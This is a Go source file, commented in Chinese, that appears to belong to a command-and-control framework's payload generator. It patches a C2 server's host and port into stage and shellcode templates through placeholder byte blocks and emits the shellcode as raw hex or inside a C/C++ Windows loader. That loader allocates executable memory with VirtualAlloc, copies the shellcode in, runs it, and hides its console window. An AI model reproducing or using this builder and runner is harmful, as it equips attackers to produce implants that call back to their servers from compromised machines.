package dl

import (
	"bytes"
	"errors"
	"fmt"
	"net"
	"net/url"
	"strconv"
	"strings"
)

// 地址/端口补丁
//
// stage、shellcode 这类小载荷把「服务端地址」写成 8 个 4 字节占位块，把「端口」
// 写成一个 2 字节占位常量，替换规则（逐字节对齐官方产物验证过）：
//
//	[0x01×4]→ip[0:4]  [0x09×4]→ip[4:8]  [0x03×4]→ip[8:12]  [0x04×4]→ip[12:16]
//	[0x05×4]→ip[16:20] [0x06×4]→ip[20:24] [0x07×4]→ip[24:28] [0x08×4]→ip[28:32]
//	0xD9 0x03 → 端口（大端 2 字节）
//
// ip 是「点分十进制字符串按 32 字节 NUL 补齐」后的内容，按 4 字节切块。
// 注意第二个占位块是 0x09（不是 0x02），这是官方模板里的既有写法。
var addrSlots = []byte{0x01, 0x09, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}

// portPlaceholder 端口占位（小端值 985 的两个字节，模板里就是这么写的）。
var portPlaceholder = []byte{0xd9, 0x03}

const addrBufSize = 32

// SplitServer 解析服务端地址。ws 模式下监听器存的是 "ws://host:port/ws" 这种
// URL，loader 只关心其中的 host 与 port（path 丢弃）。地址不合法时返回 net 的
// 原始错误文案（"missing port in address" 等），与原程序一致。
func SplitServer(server string) (string, int, error) {
	host, portStr := "", ""
	if rest, ok := cutScheme(server); ok {
		u, err := url.Parse(server)
		if err != nil {
			return "", 0, err
		}
		host, portStr = u.Hostname(), u.Port()
		_ = rest
		if portStr == "" {
			return "", 0, errors.New("missing port in address")
		}
	} else {
		var err error
		host, portStr, err = net.SplitHostPort(server)
		if err != nil {
			msg := err.Error()
			if i := strings.Index(msg, "missing port in address"); i >= 0 {
				msg = "missing port in address"
			}
			return "", 0, errors.New(msg)
		}
	}
	port, err := strconv.Atoi(portStr)
	if err != nil || port < 0 || port > 65535 {
		return "", 0, fmt.Errorf("invalid port %q", portStr)
	}
	return host, port, nil
}

func cutScheme(s string) (string, bool) {
	for _, p := range []string{"ws://", "wss://"} {
		if strings.HasPrefix(s, p) {
			return strings.TrimPrefix(s, p), true
		}
	}
	return s, false
}

// ParseConnectAddr 按官方 /api/download/stage|shellcode 的 listener 地址解析口径返回 host/port。
//
//	tcp : net.SplitHostPort(ConnectAddr)
//	ws  : url.Parse(ConnectAddr) 取 u.Host 后再 SplitHostPort
//
// 失败文案与原版一致：地址/URL 解析失败 → "host format error"；端口非数字/越界 →
// "port format error"。host 长度上限（32 字节，超长返回 "host too long"）由调用方检查。
func ParseConnectAddr(server, mode string) (string, int, error) {
	target := server
	if mode == "ws" {
		u, err := url.Parse(target)
		if err != nil || u.Host == "" {
			return "", 0, errors.New("host format error")
		}
		target = u.Host
	}
	host, portStr, err := net.SplitHostPort(target)
	if err != nil {
		return "", 0, errors.New("host format error")
	}
	port, err := strconv.Atoi(portStr)
	if err != nil || port < 0 || port > 65535 {
		return "", 0, errors.New("port format error")
	}
	return host, port, nil
}

// host32 把 host 右侧补 NUL 到 32 字节；超过 32 返回 "host too long"。
func host32(host string) ([]byte, error) {
	if len(host) > addrBufSize {
		return nil, errors.New("host too long")
	}
	b := make([]byte, addrBufSize)
	copy(b, host)
	return b, nil
}

// PatchHostPort 把已解析的 host/port 写进 stage / shellcode 模板。
func PatchHostPort(data []byte, host string, port int) error {
	buf, err := host32(host)
	if err != nil {
		return err
	}
	if port < 0 || port > 65535 {
		return errors.New("port format error")
	}
	for i, slot := range addrSlots {
		pat := []byte{slot, slot, slot, slot}
		replaceAll(data, pat, buf[i*4:i*4+4])
	}
	replaceAll(data, portPlaceholder, []byte{byte(port >> 8), byte(port)})
	return nil
}

// patchShellcodeC 按官方规则在 .c 模板里做全局十六进制转义文本替换。
func patchShellcodeC(data []byte, host string, port int) []byte {
	buf, err := host32(host)
	if err != nil {
		return data
	}
	for i, slot := range addrSlots {
		oldPat := []byte(fmt.Sprintf("\\x%02x\\x%02x\\x%02x\\x%02x", slot, slot, slot, slot))
		newPat := []byte(fmt.Sprintf("\\x%02x\\x%02x\\x%02x\\x%02x",
			buf[i*4], buf[i*4+1], buf[i*4+2], buf[i*4+3]))
		data = bytes.ReplaceAll(data, oldPat, newPat)
	}
	oldPort := []byte(fmt.Sprintf("\\x%02x\\x%02x", portPlaceholder[0], portPlaceholder[1]))
	newPort := []byte(fmt.Sprintf("\\x%02x\\x%02x", byte(port>>8), byte(port)))
	return bytes.ReplaceAll(data, oldPort, newPort)
}

// patchShellcodeHex 按官方规则在 .raw.txt 模板里做全局小写 hex 文本替换。
func patchShellcodeHex(data []byte, host string, port int) []byte {
	buf, err := host32(host)
	if err != nil {
		return data
	}
	for i, slot := range addrSlots {
		oldPat := []byte(fmt.Sprintf("%02x%02x%02x%02x", slot, slot, slot, slot))
		newPat := []byte(fmt.Sprintf("%02x%02x%02x%02x",
			buf[i*4], buf[i*4+1], buf[i*4+2], buf[i*4+3]))
		data = bytes.ReplaceAll(data, oldPat, newPat)
	}
	oldPort := []byte(fmt.Sprintf("%02x%02x", portPlaceholder[0], portPlaceholder[1]))
	newPort := []byte(fmt.Sprintf("%02x%02x", byte(port>>8), byte(port)))
	return bytes.ReplaceAll(data, oldPort, newPort)
}

// PatchAddrPort 把 host:port 写进 stage / shellcode 载荷。
func PatchAddrPort(data []byte, server string) error {
	host, port, err := SplitServer(server)
	if err != nil {
		return err
	}
	return PatchHostPort(data, host, port)
}

// replaceAll 就地替换全部出现（含重叠位置），与原程序行为一致。
func replaceAll(data, pat, val []byte) {
	for i := 0; i+len(pat) <= len(data); i++ {
		if data[i] == pat[0] && string(data[i:i+len(pat)]) == string(pat) {
			copy(data[i:i+len(val)], val)
			i += len(val) - 1
		}
	}
}

// PatchServer 只改服务端地址（不碰端口），用于传 "host:port" 的兜底场景。
func PatchServer(data []byte, host string, port int) error {
	return PatchAddrPort(data, net.JoinHostPort(host, strconv.Itoa(port)))
}

// CSource .c 输出的固定前后缀（官方模板原文）。
const (
	cPrefix = "#include <iostream>\n#include \"stdio.h\"\n#include \"Windows.h\"\n" +
		"#pragma comment(linker,\"/subsystem:\\\"windows\\\" /entry:\\\"mainCRTStartup\\\"\")\n\n" +
		"unsigned char shellcode[] = \""
	cSuffix = "\";\n\nvoid main()\n{\n" +
		"    LPVOID Memory = VirtualAlloc(NULL, sizeof(shellcode), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);\n" +
		"    memcpy(Memory, shellcode, sizeof(shellcode));\n" +
		"    ((void(*)())Memory)();\n" +
		"}"
)

// FormatHex 生成 .raw.txt：小写十六进制串，无分隔无换行。
func FormatHex(bin []byte) []byte {
	const hexdigits = "0123456789abcdef"
	out := make([]byte, 0, len(bin)*2)
	for _, b := range bin {
		out = append(out, hexdigits[b>>4], hexdigits[b&0x0f])
	}
	return out
}

// FormatC 生成 .c：C++ 壳 + "\xNN" 转义串。
func FormatC(bin []byte) []byte {
	const hexdigits = "0123456789abcdef"
	out := make([]byte, 0, len(cPrefix)+len(bin)*4+len(cSuffix))
	out = append(out, cPrefix...)
	for _, b := range bin {
		out = append(out, '\\', 'x', hexdigits[b>>4], hexdigits[b&0x0f])
	}
	return append(out, cSuffix...)
}
